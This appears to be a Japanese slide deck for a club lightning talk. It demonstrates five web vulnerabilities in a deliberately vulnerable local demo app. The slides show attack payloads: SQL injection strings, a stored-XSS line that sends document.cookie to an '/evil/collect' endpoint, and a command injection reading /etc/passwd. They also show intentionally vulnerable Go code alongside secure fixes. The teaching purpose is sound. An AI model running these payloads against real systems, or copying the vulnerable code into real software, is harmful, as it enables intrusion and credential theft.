---
marp: true
theme: default
paginate: true
size: 16:9
lang: ja
title: 部室サーバー、ちゃんと守れてますか？
description: Webアプリの脆弱性 5連発デモ
style: |
  :root {
    --accent: #d7263d;
    --safe: #1b998b;
  }
  section {
    font-family: "Hiragino Sans", "Noto Sans JP", sans-serif;
    font-size: 28px;
    padding: 56px 72px;
  }
  h1 { color: var(--accent); }
  h2 { border-bottom: 4px solid var(--accent); padding-bottom: 6px; }
  code { font-family: "JetBrains Mono", "Menlo", monospace; }
  pre { font-size: 20px; }
  table { font-size: 22px; }
  .vuln { color: var(--accent); font-weight: bold; }
  .safe { color: var(--safe); font-weight: bold; }
  .small { font-size: 20px; color: #666; }
  .cols { display: grid; grid-template-columns: 1fr 1fr; gap: 24px; }
  section.lead { text-align: center; justify-content: center; }
  section.lead h1 { font-size: 64px; }
  section.demo { background: #111; color: #eee; text-align: center; justify-content: center; }
  section.demo h1 { color: #ffcc00; font-size: 72px; }
  section.profile { font-size: 21px; padding: 40px 56px; }
  section.profile h2 { margin-bottom: 8px; }
  section.profile h3 { color: var(--accent); margin: 14px 0 4px; font-size: 24px; }
  section.profile ul { margin: 0; }
  section.profile li { margin: 2px 0; }
---

<!-- _class: lead -->
<!-- _paginate: false -->

# 部室サーバー、<br>ちゃんと守れてますか？

Webアプリの脆弱性 5連発デモ

<span class="small">シス研 LT 会</span>

---

<!-- _class: profile -->

![bg left:30% fit](avatar.jpg)

## 自己紹介

### 経歴

- **2016** 愛知工業大学 入学。モバイルネットワークを研究
- **2019** 研究室で独自のオーバーレイ・ネットワークプロトコルの開発に携わる
  - ネットワークの構築・運用、データベースやサービスの開発
- **2020** 同大学 大学院 入学。モバイルネットワークの研究を継続
- **2020** 楽天・サイバーエージェント・マネーフォワード・Sansan・ZOZO NEXT のインターンに参加
  - サーバサイドからインフラまで学ぶ

### 専門分野

モバイルネットワーク / オーバーレイ・ネットワーク / 通信プロトコル

### いま

どこかの東京の IT 企業で働いてます 🏢

---

## ⚠️ はじめに

- 今日のデモアプリは **わざと脆弱に作った** 架空の「シス研ポータル」
- ローカル（`127.0.0.1`）でのみ動かしています
- **他人のサービスで試すと不正アクセス禁止法違反** です
  - 試すなら自分の環境・CTF・演習サイトで

---

## 今日のデモ：シス研ポータル

- 右上のスイッチで **<span class="vuln">🔓脆弱モード</span> / <span class="safe">🔒安全モード</span>** を切り替え
- 「攻撃が成功する → 対策すると防げる」を同じ画面で見せます

| # | 脆弱性 | 場所 |
|---|--------|------|
| 1 | SQLインジェクション（認証回避） | ログイン |
| 2 | SQLインジェクション（UNION） | 掲示板の検索 |
| 3 | 格納型XSS → セッションハイジャック | 掲示板の投稿 |
| 4 | IDOR（アクセス制御の不備） | マイページ |
| 5 | OSコマンドインジェクション | サーバー管理（ping） |

---

## 1. SQLインジェクション（認証回避）

ユーザー名に `admin' --` 、パスワードは何でもOK

```go
// VULNERABLE: 入力値を文字列結合で SQL に埋め込んでいる
query = fmt.Sprintf(
    "SELECT id, username FROM users WHERE username = '%s' AND password = '%s'",
    username, password)
```

実際に実行される SQL：

```sql
SELECT id, username FROM users WHERE username = 'admin' --' AND password = '...'
```

→ `--` 以降は **コメント**。パスワード確認が消えて部長としてログイン 🎉

---

<!-- _class: demo -->

# DEMO 1

ログイン画面で `admin' --`

---

## 2. SQLインジェクション（UNION）

掲示板の検索に入力：

```sql
' UNION SELECT id, username, password, role FROM users --
```

```go
// VULNERABLE: 検索語を文字列結合
query = "SELECT id, author, body, created_at FROM posts " +
    "WHERE body LIKE '%" + q + "%' ORDER BY id DESC"
```

→ 投稿一覧に **全ユーザーの平文パスワード** が並ぶ
<span class="small">（パスワードを平文保存しているのも別のダメポイント）</span>

---

<!-- _class: demo -->

# DEMO 2

掲示板の検索に UNION

---

## 3. 格納型XSS → セッションハイジャック

掲示板にこれを投稿：

```html
<img src=x onerror="fetch('/evil/collect?c='+document.cookie)">
```

```go
// VULNERABLE: template.HTML にするとエスケープされずにそのまま出力される
BodyHTML: template.HTML(body),
```

1. alice が罠を投稿
2. OB会長が掲示板を **開くだけ** で Cookie が攻撃者に届く
3. 攻撃者はその Cookie で **OB会長に成りすまし**

---

<!-- _class: demo -->

# DEMO 3

罠の投稿 → OB会長が閲覧 → 😈 成りすまし

---

## 4. IDOR（アクセス制御の不備）

マイページの URL を `/users/3` → `/users/1` に書き換えるだけ

```go
if !isVuln() {
    // SECURE: 「ログインしているか」だけでなく
    //         「その資源を見る権限があるか」を確認
    if userID != currentUser(r).UserID {
        http.Error(w, "403 Forbidden", http.StatusForbidden)
        return
    }
}
// VULNERABLE: ID さえ指定すれば誰のデータでも返してしまう
```

→ 部長の秘密メモ「root パスワードは付箋に書いてモニターに貼ってある」が丸見え

---

## 5. OSコマンドインジェクション

サーバー管理ツールの ping に入力：

```sh
127.0.0.1; cat /etc/passwd
```

```go
// VULNERABLE: シェル経由で文字列結合したコマンドを実行
command = "ping -c 2 -W 1 " + host
out, _ := exec.CommandContext(ctx, "sh", "-c", command).CombinedOutput()
```

→ `;` の後ろが **別のコマンドとしてサーバー上で実行** される

---

<!-- _class: demo -->

# DEMO 4 & 5

`/users/1` と `127.0.0.1; cat /etc/passwd`

---

## 対策：安全モードにすると…

<div class="cols">
<div>

**SQLi** → プレースホルダ
```go
query = "SELECT id, username FROM users " +
  "WHERE username = ? AND password = ?"
row = db.QueryRow(query, username, password)
```

**XSS** → 自動エスケープ + CSP + HttpOnly
```html
<div>{{.Body}}</div>
```

</div>
<div>

**IDOR** → リソース単位の認可チェック

**コマンドインジェクション** → 入力検証 + シェルを介さない
```go
ip := net.ParseIP(strings.TrimSpace(host))
args := []string{"-c", "2", "-W", "1", ip.String()}
exec.CommandContext(ctx, "ping", args...)
```

</div>
</div>

---

<!-- _class: demo -->

# DEMO 6

安全モードで同じ攻撃 → すべて失敗

---

## まとめ

- 脆弱性の多くは **「入力をそのまま信じた」** ことが原因
  - SQL・HTML・シェルに **文字列結合で混ぜない**
  - フレームワーク・ライブラリの安全な仕組み（プレースホルダ、自動エスケープ）を使う
- **認証（誰か）** と **認可（何をしてよいか）** は別物
- 1つの対策に頼らず **多層防御**（CSP, HttpOnly, 入力検証…）
- もっと知りたい人へ：IPA「安全なウェブサイトの作り方」、OWASP Top 10

---

<!-- _class: lead -->
<!-- _paginate: false -->

# ありがとうございました

<span class="small">デモアプリのコードはリポジトリにあります（※ローカル専用）</span>
